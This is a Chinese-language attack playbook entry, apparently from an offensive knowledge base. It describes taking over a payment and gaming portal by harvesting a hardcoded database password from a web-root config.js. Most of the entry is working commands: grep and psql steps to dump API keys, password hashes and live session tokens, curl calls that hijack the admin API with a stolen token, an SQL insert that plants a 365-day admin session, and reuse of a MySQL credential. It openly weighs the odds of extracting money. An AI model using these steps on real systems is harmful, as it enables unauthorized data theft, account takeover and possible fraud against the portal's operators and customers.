# 门户后端 config.js fallback 明文口令 → 生产库全量读取 → 管理 API 接管

## 0. 结论

- Web 根目录下的后端 `config.js` 以 `process.env.X || '<明文>'` 的 fallback 形式硬编码生产库口令，
  文件属主对 `www` 用户可读（本环境 uid=1000）。
- 该口令在目标主机本地 `127.0.0.1:5432` 认证通过，可全量读取门户生产库：
  运营商 API Key、客户账号（含密码哈希/透支额度）、有效会话 token、信用流水、支付记录。
- 库内 `customer_sessions` 的管理员 token 可直接调门户管理 API，`/portal/api/me` 返回 `role=admin`，
  管理端列表接口返回真实业务数据 → 管理面接管。
- 同一后端源码里还明文写着同机 MySQL 风控库口令（`ALL PRIVILEGES` 于该库），构成第二套复用面。
- **能力边界（如实）**：未取得外部资金下发能力，未发生真实到账。门户后端没有 payout/withdraw 代付接口，
  NOWPayments 相关只用于收单 + IPN 入账，外部代付仍卡在 JWT+2FA 与商户 IP 白名单。
  本轮未对任何资金表做写操作。

> 与相邻条目的分工：`postgresql-leaked-backup-admin-credential-owner-multidb-fund` 讲的是**备份里取到的
> 另一个管理员角色**在多资金库的属主权限；本条是**另一处明文入口**（站点 config.js fallback）→
> **另一个库**（门户库）→ 会话 token 接管理 API，两者口令与影响面都不同，可互相补充。

## 1. 前置条件

1. 目标主机上一个低权 web 执行入口（本例 `uid=1000(www)`，能跑 shell/命令）；
2. 能读站点目录（`/www/wwwroot/<site>/`），Web 目录内的后端源码默认对 www 可读；
3. 主机自带 `psql`（宝塔/一体化镜像通常有；没有就 `docker exec` 进库容器或找 `/usr/pgsql-*/bin/psql`）。

## 2. 定位明文凭据

```bash
# 关键模式：process.env.X || '<字面量>' —— 环境变量缺失时直接退回硬编码值
grep -rnE "process\.env\.[A-Z_]+ *\|\| *'" /www/wwwroot/<site>/ --include=*.js | head -50

sed -n '1,60p' /www/wwwroot/<site>/backend/config.js
```

典型回显形态（值已脱敏）：

```js
DB_USER:     process.env.DB_USER     || '<REDACTED_DB_USER>',
DB_PASS:     process.env.DB_PASS     || '<REDACTED_DB_PASS>',
DB_NAME:     process.env.DB_NAME     || '<REDACTED_DB_NAME>',
RISK_INTERNAL_SECRET: process.env.RISK_INTERNAL_SECRET || '<REDACTED>',
NOWPAY_KEY: ' <REDACTED>', NOWPAY_IPN: '<REDACTED>'
```

判据：出现 `|| '<非空字面量>'` 的 DB_PASS 即候选；但**必须**用下一步 psql 实测确认它仍有效
（生产环境可能已用环境变量覆盖）。

## 3. 验证口令并量化影响面（只读）

```bash
export PGPASSWORD='<REDACTED_DB_PASS>'
psql -w -h 127.0.0.1 -U <REDACTED_DB_USER> -d <REDACTED_DB_NAME> -tAc "select count(*) from api_clients;"
# 期望：返回行数（本例 616）→ 口令有效且有该表读权限
```

```sql
-- 表清单
select table_name from information_schema.tables where table_schema='public' order by 1;
-- 客户表结构（本例含 email/pass_hash/reset_token_hash/allow_negative/overdraft_limit/role）
select column_name||':'||data_type from information_schema.columns where table_name='customers';
-- 有效会话 token（管理员优先）
select token,customer_id,created_at,expires_at from customer_sessions
 where expires_at>now() order by expires_at desc limit 20;
```

本例实测行数（用于快速对比环境是否同一份数据）：
`api_clients=616`、`customers=611`（role: admin 1 / reseller 3 / customer 607）、
`customer_sessions=1838`、`credit_ledger=74410`、`payments=427`。

**对照实验（很重要，用来证明是"新口径"而不是同一账号）**：用同库的旧角色连接，
若出现 `connect 成功 → 查询 permission denied`，说明新拿到的角色权限更高，是权限跳板。

## 4. 用库内会话 token 接管管理 API（只读验证）

```bash
TOKEN='<从 customer_sessions 取到的管理员 token>'
curl -sk -H "Authorization: Bearer $TOKEN" https://<portal-host>/portal/api/me
# 期望：{"email":"<REDACTED>","role":"admin","is_admin":true,...}

curl -sk -H "Authorization: Bearer $TOKEN" "https://<portal-host>/portal/api/admin/customers?limit=3"
curl -sk -H "Authorization: Bearer $TOKEN" "https://<portal-host>/portal/api/admin/shops"
# 期望：返回真实客户记录/店铺与实时余额
```

判据：`/portal/api/me` 的 `role`/`is_admin` 与库内该 customer_id 的角色一致，管理端列表返回真实数据
→ 完全接管管理 API。

### 持久化（写操作，仅在授权与可回滚时做）

```sql
insert into customer_sessions(token,customer_id,created_at,expires_at)
values('<new_random_token>',<admin_customer_id>,now(),now()+interval '365 days');
```

新建 token 后应立刻用 `/portal/api/me` 复核；报告里必须写明这是一次写操作并给出回滚方式
（按 token 删除该行）。

## 5. 第二套面：同源后端里的 MySQL 风控库

```bash
grep -rnE "mysql://|mysql\.create|password" /www/wwwroot/<site>/backend/ | head -30
# 典型：riskDb() 里 'mysql://<user>:<REDACTED>@localhost:3306/<db>'

mysql -h 127.0.0.1 -u <user> -p'<REDACTED>' -e 'SHOW GRANTS;'
# 判据：GRANT ALL PRIVILEGES ON `<risk_db>`.*  → 可读写
```

本例可读玩家/API/店铺/游戏统计类表（量级：玩家 8.6 万、API 958、店铺 64、游戏统计千万级），
店铺余额表可读真实余额。

## 6. 判据汇总

| 观察 | 结论 |
|---|---|
| config.js 中 `DB_PASS: process.env.X \|\| '<字面量>'` | 明文凭据落盘，候选口令 |
| psql 认证通过且 `select count(*)` 有数 | 口令有效，构成未授权数据库访问 |
| 旧角色 `connect 成功 + permission denied` | 新角色权限更高，是权限跳板 |
| `customer_sessions` 中取到 admin token，`/portal/api/me` role=admin | 管理 API 接管成立 |
| 同源源码含 MySQL DSN 且 `SHOW GRANTS` 为 ALL PRIVILEGES | 第二套持久化复用面 |

## 7. 失败时的常见原因

1. `password authentication failed`：口令已轮换，或该明文只是模板占位；重新 grep 最新配置/环境变量。
2. `permission denied for table`：该角色只是普通用户；查 `\du`、
   `information_schema.role_table_grants` 找有权限的表/库，或换 pg-bridge 等其它明文来源。
3. `no pg_hba.conf entry for host "127.0.0.1"`：pg_hba 只放行 unix socket，
   改 `psql -h /var/run/postgresql ...`。
4. `connection refused`：库只监听其它网段，先 `ss -lntp | grep 5432` 确认，再从同网段立足点打。
5. `psql: command not found`：`docker ps` 找库容器 `docker exec -it <c> psql ...`，或找 `/usr/pgsql-*/bin/psql`。
6. token 打 `/portal/api/me` 401：会话已过期或被吊销；优先取 `expires_at` 最新的 admin 会话，
   或换 customer_id 对应的其它有效会话。
7. 误把"能读库"当成"能出金"：资金下发还依赖支付通道商户号与签名密钥（与 DB 凭据是两套东西），
   没有代付接口/到账就不能写"打穿"。

## 8. 修复建议（给防守方）

轮换两套数据库口令、`RISK_INTERNAL_SECRET`、NOWPayments Key/IPN；
清空 `customer_sessions` 并强制管理员重登；`config.js` 移出 Web 根目录并设 600；
管理 API 增加二次认证与来源限制；MySQL 账号按最小权限拆分。
